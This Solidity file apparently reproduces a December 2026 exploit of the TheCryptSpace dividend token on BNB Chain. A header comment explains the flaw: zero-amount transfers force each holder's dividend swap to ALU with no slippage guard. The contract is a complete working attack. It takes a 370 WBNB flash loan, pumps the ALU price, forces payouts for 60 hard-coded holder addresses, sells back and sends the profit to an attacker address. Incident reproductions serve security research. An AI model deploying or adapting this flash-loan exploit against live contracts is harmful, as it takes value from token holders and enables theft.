// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-16 TheCryptSpace incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a PancakeSwap V3 flash loan of
// 370 WBNB supplies the working capital, so the contract starts empty and the WBNB
// left after the loan is repaid is the profit.
//
// TheCryptSpace pays holder dividends in ALU. The distributor holds the dividends as
// BNB and, when a holder is paid, swaps that holder's BNB to ALU on PancakeSwap V2
// with a minimum output of 0, then forwards the ALU. Any CRYPT transfer FROM a holder
// triggers the payout (via distributor.setShare), and a zero-amount transferFrom needs
// no allowance, so anyone can force any holder's payout at any time. The attacker pumps
// the ALU/WBNB price ~10x with the flash loan, forces 60 holders' payouts (each a buy
// at the inflated price with no slippage guard), then sells its ALU back into the pair
// the forced buys paid into and repays. One round trip nets 0.889746 WBNB.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant ALU = IERC20(0x8263CD1601FE73C066bf49cc09841f35348e3be0);
    IERC20 constant CRYPT = IERC20(0x9C0C8156b268A4432191A282BdF4287019526cCe);
    address constant CRYPT_PAIR = 0xA6F4d0383d8eDd48Fbea6FeCB09BA6fd9B85DFa9;
    IPancakeV3Pool constant V3_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // token0 USDT, token1 WBNB
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    uint256 constant LOAN = 370 ether;

    function run() external payable {
        address[] memory holders = _holders();
        // Flash-borrow 370 WBNB; the whole attack runs inside the callback.
        V3_POOL.flash(address(this), 0, LOAN, abi.encode(holders));
        uint256 profit = WBNB.balanceOf(address(this));
        WBNB.transfer(ATTACKER, profit);
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata data) external {
        require(msg.sender == address(V3_POOL), "not the pool");
        address[] memory holders = abi.decode(data, (address[]));
        WBNB.approve(address(ROUTER), type(uint256).max);
        ALU.approve(address(ROUTER), type(uint256).max);

        // 1. Buy ALU with the whole loan: the ALU/WBNB price goes up about 10 times.
        swap(address(WBNB), address(ALU), LOAN);

        // 2. A zero transfer from each holder makes the distributor swap that holder's pending BNB to ALU
        //    now, with no minimum output -- a forced buy at the price the step above inflated.
        for (uint256 i = 0; i < holders.length; i++) {
            CRYPT.transferFrom(holders[i], CRYPT_PAIR, 0);
        }

        // 3. Sell the ALU back into the pair the forced buys paid into.
        swap(address(ALU), address(WBNB), ALU.balanceOf(address(this)));

        // 4. Repay the flash loan plus its fee; the WBNB left over is the profit.
        WBNB.transfer(address(V3_POOL), LOAN + fee1);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }

    // The 60 holders with pending dividends, in the order the attack transaction passed them.
    function _holders() internal pure returns (address[] memory h) {
        h = new address[](60);
        h[0] = 0x107b89c7674ba6e38161e4795b520938F5dB4Aea;
        h[1] = 0x6b300Dc5F8fe6E2E94aba4265390F63BBa6458f4;
        h[2] = 0x1cd6038b4dF0Abd20cB5132568b6582a5b411dF5;
        h[3] = 0xb7C45A37977eC7EE3772ffb131d7F2e07c838f12;
        h[4] = 0x1830Db7B18c0B121608E811Fe014De0e48939397;
        h[5] = 0xE86573d5a32bF3A9Bd31a7782ae0C72ed1A586Ae;
        h[6] = 0x3A646dAC12A462911f3657495aa6876058F6cFc1;
        h[7] = 0x85C3D25bb569FE6915CE128e1eE5cDCd8b0d9947;
        h[8] = 0x5cdb8395583a18b2b147113203668eC3845Ff39f;
        h[9] = 0xc961dF655e5C1Ab2aBb2053DB29D2995F397d160;
        h[10] = 0x3B88B06E89ddA033eD5Eec09B0546BF63e4fEaC0;
        h[11] = 0x47261aDf8DCB93B996F4d149702af0bcb8965839;
        h[12] = 0x2c7Ba425f07c11fc685fC4F4B82632f9782F4930;
        h[13] = 0x801d0C05DED5dacCB340148f59fddD5B7f85945C;
        h[14] = 0x548E03C19A175A66912685F71e157706fEE6a04D;
        h[15] = 0x08D3276910B55f29d0d9704779bd999F655E85e9;
        h[16] = 0xeba1cf5E9b72722585cc224A7B4F074f5D74d3F7;
        h[17] = 0xdE328c084090c62aB1d79CCa4b01d5a709510417;
        h[18] = 0xcd2300A848b67AEC8f9A2eE0158c4f097f3FF898;
        h[19] = 0xda675E074EC6fD596291235bA8b019A0666Ab069;
        h[20] = 0xA9Cf66013113de8d3277F39C6d9f7Ece44c093d9;
        h[21] = 0x51496c8482D752C0646Abc6D8D3B76608126baC9;
        h[22] = 0xCFF0E444ec572e2031d26Ef6Da15DEe02Aa39272;
        h[23] = 0x3b47629cE2Cb538Eac533528258d109347586ba9;
        h[24] = 0x6eeD53f2Ede759493e42CAB483Dc681B272a573c;
        h[25] = 0xB686D2b7F6e6f71CA9b6787aCa103660A68F48Ad;
        h[26] = 0x6f012BcDD2280CD22C0bC284E77667A8BDA1DB30;
        h[27] = 0xD67eEaBE09F19D646f55fD3B32Fc4Bb54eCdE5aA;
        h[28] = 0x501d67e9f10a9C42D73Ff1EA8F7F30Bb6F7a6D0E;
        h[29] = 0x172081575A69CFda6C6D977Dd522005f4a74c882;
        h[30] = 0x787B78Dd1485b24D9714BD635cC915BCfD7e2673;
        h[31] = 0xBb1aBdAf1553353D1b7eee3F8599FE77B4945140;
        h[32] = 0xA7B28f2ff50aC0D0FeF5Ee765f91A09568f80b83;
        h[33] = 0x529edD10C3c7F8d814eB29D91274dDd9298552De;
        h[34] = 0x62E4E9E5536144Ccdb9fD4AF9364a088a40ac7Fc;
        h[35] = 0xe40c891e1F793c1583c2dcaAb2Da53E002A1CE65;
        h[36] = 0x9B3f5da67877719306545cea23dfB5C3dC49dF0B;
        h[37] = 0xacc9c7b57ac2095953E62a42058A4a33D3e7Bb25;
        h[38] = 0xf57ACD88e03C42c0D1ee480f855e100F8b4e9277;
        h[39] = 0x0c279d366aD3c7De685DA7DA58266ACA8E658bcC;
        h[40] = 0xC85A98488b2C90e49780fb15d89133a0EC72dfc2;
        h[41] = 0x9F9df7cA533c8D24dF8Ef7A0EEEC4551BC1de36E;
        h[42] = 0xB9899fB88f8C963DAB6D2B416bc41E668f99b021;
        h[43] = 0x6Ef20bF6F8F0017c1E6170403B8CEBa7D431A033;
        h[44] = 0x8956eDe8EBe8192223079Aa1AF12908bb3d3dd68;
        h[45] = 0x4258F73e250A8833451D15DA51eB4F87FacC3d9d;
        h[46] = 0x92af1e08850d47E4E1b308Ae65F01377B38aa526;
        h[47] = 0x7180aa7488eE9B15bf8596Bb25447Eb45f64BB02;
        h[48] = 0xbd1202af7A32EC13D3FA0D0fB97cd6A8862E1195;
        h[49] = 0xc02bb27a26876f624928cD74F4Ff2dCFaE027a18;
        h[50] = 0x6b67ca50ba35c5eB1B0718b8F61DF56Fd279Fcc9;
        h[51] = 0x0e922EE2D7f0e9520341f52c492ad6b53D13eA8c;
        h[52] = 0xC6CF39d0a727a2a8BdDC200900AE59fBBE9881b8;
        h[53] = 0xA8966eB5Bb923445f7d077579EeFFeFDDa6869aE;
        h[54] = 0xf1C31A6e63f229e12Ce58116a558A56e557B76fE;
        h[55] = 0x0e90042d115a276E2d22C3Da2E72D47935296825;
        h[56] = 0xAb4472b8E24876b16192cbB8622731bC609ED00e;
        h[57] = 0x598CC099C3354B7b15f445534393431238D56bE7;
        h[58] = 0x00Ab0Fb7AAF5B8CF01DCBF83ddb5F3e4CDac21ab;
        h[59] = 0x5D9d97C6cF0a72565c84Ad841bd60749b1735F92;
    }
}
